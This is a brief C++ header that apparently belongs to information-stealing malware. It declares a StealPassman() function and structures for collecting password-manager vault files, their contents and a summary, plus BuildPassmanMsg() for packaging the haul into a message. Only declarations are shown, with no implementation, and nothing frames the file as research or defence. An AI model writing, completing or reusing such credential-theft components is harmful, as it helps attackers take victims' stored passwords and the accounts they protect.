#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct PassFile {
    std::string rel;
    std::vector<uint8_t> data;
};

struct PassmanOut {
    bool found = false;
    long nfiles = 0;
    std::vector<std::string> vaults;
    std::vector<PassFile> files;
    std::string summary;
};

PassmanOut StealPassman();
std::string BuildPassmanMsg(const PassmanOut& p);
